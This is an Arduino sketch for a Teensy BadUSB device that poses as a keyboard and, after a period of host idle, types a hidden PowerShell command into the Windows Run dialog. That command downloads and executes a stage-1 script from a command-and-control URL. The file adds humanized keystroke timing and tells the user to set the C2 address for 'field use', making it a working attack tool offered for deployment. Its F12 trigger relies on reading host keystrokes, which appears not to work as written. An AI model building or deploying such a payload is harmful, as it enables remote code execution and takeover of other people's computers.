// badusb.ino — BadUSB stage-0 delivery (Teensy 2.0 / 3.x / 4.x, Arduino IDE)
//
// Behavior:
//   - Plugs in as a standard HID keyboard (no drivers on the target).
//   - Arms after ARMS_DELAY_MS of host idle, or immediately on F12 press.
//   - Opens the Windows Run dialog (Win+R), types the stage-1 one-liner, Enter.
//   - Humanized typing: 80-250ms per key + occasional longer "thinking" pauses.
//   - One-shot per plug session; re-arm window of REARM_MS for lab testing.
//
// NOTE on triggers: the original plan called for Ctrl+Alt+F12, but Teensy's
// Keyboard class does not reliably expose modifier release events needed to
// detect that combo, so F12 alone is the manual trigger (documented tradeoff).
//
// CHANGE C2_URL before flashing for field use.

#include <Keyboard.h>

#define C2_URL        "http://127.0.0.1:8443"  // <- replace with field C2 URL
#define ARMS_DELAY_MS 5000                     // auto-arm after this much idle
#define REARM_MS      60000                    // may re-fire after this long
#define KEY_MIN_MS    80                       // humanized per-key delay range
#define KEY_MAX_MS    250

static unsigned long lastActivity = 0;
static bool armed = false;
static bool firedOnce = false;
static unsigned long firedAt = 0;

static unsigned long keyDelay() {
    return (unsigned long)(KEY_MIN_MS + random(KEY_MAX_MS - KEY_MIN_MS));
}

// Humanized single-character press. Teensy Keyboard.press() takes ASCII directly.
static void typeChar(char c) {
    if (c == '\n') {
        Keyboard.press(KEY_RETURN);
        delay(keyDelay());
        Keyboard.releaseAll();
    } else if (c == ' ') {
        Keyboard.press(KEY_SPACE);
        delay(keyDelay());
        Keyboard.releaseAll();
    } else {
        Keyboard.press((uint8_t)c);
        delay(keyDelay());
        Keyboard.release((uint8_t)c);
    }
}

static void typeString(const char *s) {
    while (*s) {
        typeChar(*s++);
        // occasional "thinking" pause, like a real person
        if (random(100) < 8) delay(300 + random(900));
    }
}

static void fire() {
    char cmd[256];
    snprintf(cmd, sizeof(cmd), "powershell -w hidden -nop -c iex(irm %s/s1.ps1)", C2_URL);

    // Win+R -> Run dialog
    Keyboard.press(KEY_LEFT_WIN);
    delay(keyDelay());
    Keyboard.press('r');
    delay(keyDelay());
    Keyboard.releaseAll();
    delay(600 + random(800));   // let the dialog appear

    typeString(cmd);
    delay(400 + random(600));
    Keyboard.press(KEY_RETURN);
    delay(120);
    Keyboard.releaseAll();

    firedOnce = true;
    firedAt = millis();
}

void setup() {
    Keyboard.begin();
    delay(1500);                 // let the host finish enumerating us
    lastActivity = millis();
}

void loop() {
    unsigned long now = millis();

    if (Keyboard.available()) {
        int k = Keyboard.read();   // press or release event; either counts as activity
        lastActivity = now;
        if (k == KEY_F12) armed = true;   // manual trigger
    }

    // auto-arm after idle
    if (!armed && !firedOnce && (now - lastActivity > ARMS_DELAY_MS)) {
        armed = true;
    }

    // one-shot with re-arm window (lab convenience; field: replug to re-fire)
    if (firedOnce && (now - firedAt > REARM_MS)) {
        firedOnce = false;
        lastActivity = now;       // restart the idle clock
    }

    if (armed && !firedOnce) {
        armed = false;
        fire();
    }
}
